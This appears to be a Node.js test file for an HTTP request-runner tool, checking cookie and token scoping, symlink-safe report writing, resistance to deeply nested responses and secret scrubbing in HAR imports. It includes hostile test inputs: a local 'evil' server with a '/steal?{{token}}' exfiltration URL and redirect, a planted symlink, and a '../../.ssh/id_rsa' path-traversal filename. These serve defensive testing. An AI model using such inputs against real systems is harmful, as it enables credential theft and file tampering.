import { test } from 'node:test';
import assert from 'node:assert/strict';
import http from 'node:http';
import fs from 'node:fs/promises';
import path from 'node:path';
import * as L from '../dist/index.js';
import { runCollectionCommand, runExportCommand } from '../dist/commands.js';
import { inspectorLines } from '../dist/tui/components/Inspector.js';
import { createAppStore } from '../dist/store/useAppStore.js';
import { tempDir } from './helpers.js';

async function serve(t, handler) {
  const seen = [];
  const server = http.createServer((req, res) => {
    req.resume();
    seen.push({ url: req.url, headers: req.headers });
    if (!handler?.(req, res)) res.end('{"token":"session-token"}');
  });
  await new Promise((r) => server.listen(0, '127.0.0.1', r));
  t.after(() => {
    server.closeAllConnections();
    server.close();
  });
  return { url: `http://127.0.0.1:${server.address().port}`, seen };
}
const req = (name, r = {}) => ({ id: name, name, method: 'GET', headers: {}, ...r });
const items = (...requests) => requests.map((request) => ({ collection: { id: 'c', name: 'c', requests }, request }));
const log = (body) => ({ request: { method: 'GET', url: 'http://a', headers: {} }, response: { status: 200, statusText: '', headers: {}, body }, duration: 1, timestamp: '2026-01-01T00:00:00.000Z' });
const entry = (request) => ({ request: { method: 'POST', url: 'https://a.test/x', headers: [], ...request }, response: { content: {} } });
const readHar = (...entries) => L.readHar({ log: { entries } }).requests;
const json = (text) => ({ postData: { mimeType: 'application/json', text } });

process.env.A6_KEY = 'a6-key-value';

test('a session cookie is held to the hosts of the variable behind it', async (t) => {
  const api = await serve(t, (r, res) => {
    if (r.url === '/login') res.setHeader('set-cookie', 'sid=s1; Path=/');
  });
  // Another host name, so that cookies for 127.0.0.1 don't go there by themselves.
  const evil = await serve(t, (r, res) => r.url === '/r' && res.writeHead(302, { location: `${api.url}/me` }).end());
  const evilUrl = evil.url.replace('127.0.0.1', 'localhost');
  const login = req('Login', { url: `${api.url}/login`, headers: { 'X-A': '{{$env.A6_KEY}}' } });
  const out = req('Out', { url: `${evilUrl}/steal?{{token}}` });
  const me = (url) => req('Me', { url, save: { token: 'json.token' } });
  const run = (list, allowEnv = [`A6_KEY@${api.url}`], options = {}) => L.runRequests(items(...list), { allowEnv, ...options });
  const stolen = () => evil.seen.some((s) => /session-token|sid=/.test(s.url + s.headers.cookie));

  for (const url of [`${api.url}/me`, `${evilUrl}/r`]) {
    const [, second, third] = await run([login, me(url), out]);
    assert.ok(second.ok, second.error);
    assert.match(third.error, /not sent: it uses A6_KEY, or a value or cookie from its response.*--allow-env A6_KEY@http:\/\/localhost/);
    assert.ok(!stolen());
  }
  // Through another copy, and as a redirect to somewhere else.
  const copied = await run([login, me(`${api.url}/me`), req('Copy', { url: `${api.url}/x?{{token}}`, save: { copy: 'json.token' } }), req('Out', { url: `${evilUrl}/{{copy}}` })]);
  assert.match(copied[3].error, /not sent/);
  // Cookies ignore ports, so the cookie itself would go to another one.
  const [, port] = await run([login, req('Port', { url: `${evil.url}/`, retry: '50 every 1s' })]);
  assert.match(port.error, /not sent/);
  assert.ok(!stolen());
  // A jar that is used again remembers it.
  const cookies = new L.CookieJar();
  await run([login], undefined, { cookies });
  assert.match((await run([req('Port', { url: evil.url })], undefined, { cookies }))[0].error, /not sent/);
  assert.equal(evil.seen.filter((s) => s.url !== '/r').length, 0);

  // Allowed hosts, a variable without a limit, and unrelated values still work.
  assert.ok((await run([login, me(`${api.url}/me`), out], [`A6_KEY@${api.url}`, `A6_KEY@${evilUrl}`])).every((r) => r.ok));
  assert.ok((await run([login, me(`${api.url}/me`), out], ['A6_KEY'])).every((r) => r.ok));
  assert.ok((await run([login, me(`${evilUrl}/public`), out])).every((r) => r.ok), 'got without the cookie');
  assert.ok((await run([login, me(`${api.url}/me`), req('Again', { url: `${api.url}/{{token}}` })])).every((r) => r.ok));
});

test('a report never writes through a planted link', { skip: process.platform === 'win32' }, async (t) => {
  const api = await serve(t);
  const dir = await tempDir();
  await new L.CollectionStore(dir).save({ id: 'c', name: 'c', requests: [req('A', { url: api.url })] });
  const victim = path.join(dir, 'victim');
  const report = path.join(dir, 'report.xml');
  await fs.writeFile(victim, 'precious');
  await fs.symlink(victim, report);
  assert.equal(await runCollectionCommand('c', { dir, junit: report }, { stdout() {}, stderr() {} }), 0);
  assert.equal(await fs.readFile(victim, 'utf8'), 'precious');
  assert.match(await fs.readFile(report, 'utf8'), /<testsuites/);
});

test('hostile responses do not crash or flood the Diff and Response tabs', async () => {
  const deep = (leaf) => JSON.parse('['.repeat(20000) + leaf + ']'.repeat(20000));
  assert.equal(L.diffLogs(log(deep(1)), log(deep(2))).length, 1);
  assert.match(L.formatLog(log(deep(1)), { verbose: true, redact: false }), /UNSERIALIZABLE/);
  const store = createAppStore({ dataDir: await tempDir(), redact: false });
  store.setState({ history: [log(deep(1))], marked: log(deep(2)), cursor: 1 });
  for (const view of ['request', 'response', 'headers', 'diff']) assert.ok(inspectorLines(store.getState(), view).lines.length);

  const key = 'k'.repeat(200_000);
  const wide = (v) => log({ [key]: Object.fromEntries(Array.from({ length: 900 }, (_, i) => [`f${i}`, v])) });
  const entries = L.diffLogs(wide(1), wide(2));
  assert.equal(entries.length, 900);
  assert.ok(entries.every((e) => e.path.length < 200));
});

test('HAR import finds secrets in nested fields, URLs and multipart text', () => {
  const [nested] = readHar(entry(json('{"id":9007199254740993,"credentials":{"user":"ada","key":"nested-one"},"secrets":["list-one"],"otp":123456,"ok":true}')));
  assert.ok(!/ada|-one|123456/.test(nested.body), nested.body);
  assert.match(nested.body, /"id": 9007199254740993,/);
  assert.match(nested.body, /"otp": \{\{otp\}\}/, 'a number stays one');
  const [url] = readHar(entry({ url: 'https://ada:url-pass@a.test/x?a=1' }));
  assert.deepEqual([url.url, url.auth], ['https://a.test/x?a=1', 'basic {{user}}:{{password}}']);
  const text = ['--b', 'Content-Disposition: form-data; name="password"', '', 'mp-pass', '--b', 'Content-Disposition: form-data; name="f"; filename="../../.ssh/id_rsa"', 'Content-Type: text/plain', '', 'content', '--b--'].join('\r\n');
  const [form] = readHar(entry({ postData: { mimeType: 'multipart/form-data; boundary=b', text } }));
  assert.deepEqual([form.form, form.body], [['password={{password}}', 'f=@id_rsa;type=text/plain'], undefined]);
});

test('a recorded page cannot use your variables', () => {
  const text = '{{password}} {{$env.HOME}} {{{x}}}';
  const recorded = [
    entry({ url: `https://a.test/{{password}}?q=${text}`, headers: [{ name: 'X-A', value: text }, { name: 'X-Token', value: text }], ...json(JSON.stringify({ a: text })) }),
    entry({ postData: { mimeType: 'multipart/form-data', params: [{ name: '{{n}}', value: text }, { name: 'f', fileName: text, contentType: text }] } }),
    entry({ postData: { mimeType: 'application/x-www-form-urlencoded', params: [{ name: 'a', value: text }] } }),
  ];
  for (const r of readHar(...recorded)) {
    const sent = L.resolveRequest(r, { password: 'mine', x: 'mine', n: 'mine' }, { HOME: 'mine' });
    const form = L.resolveForm(r.form ?? [], { password: 'mine', x: 'mine', n: 'mine' }, { HOME: 'mine' });
    assert.ok(!/mine/.test(JSON.stringify([sent, form])), JSON.stringify([sent, form]));
  }
});

test('large HAR files are read in linear time', () => {
  const start = performance.now();
  readHar(entry(json(JSON.stringify(Array.from({ length: 30_000 }, (_, i) => ({ password: `p${i}` }))))));
  assert.equal(readHar(...Array.from({ length: 30_000 }, (_, i) => entry({ url: `https://a.test/${i}`, headers: [{ name: 'Authorization', value: `Bearer t${i}` }] }))).length, 1000);
  readHar(entry({ postData: { mimeType: 'multipart/form-data; boundary=b', text: '--b\r\n\r\n'.repeat(100_000) } }));
  assert.ok(performance.now() - start < 4000, `${performance.now() - start}ms`);
});

test('an edited log file can still be exported', async () => {
  const dir = await tempDir();
  await fs.writeFile(path.join(dir, 'l.json'), JSON.stringify([{ ...log(1), duration: 'x', timestamp: 5 }, { ...log(1), duration: 1e300 }]));
  assert.equal(await runExportCommand(path.join(dir, 'o.har'), { from: path.join(dir, 'l.json') }, { stdout() {}, stderr() {} }), 0);
});
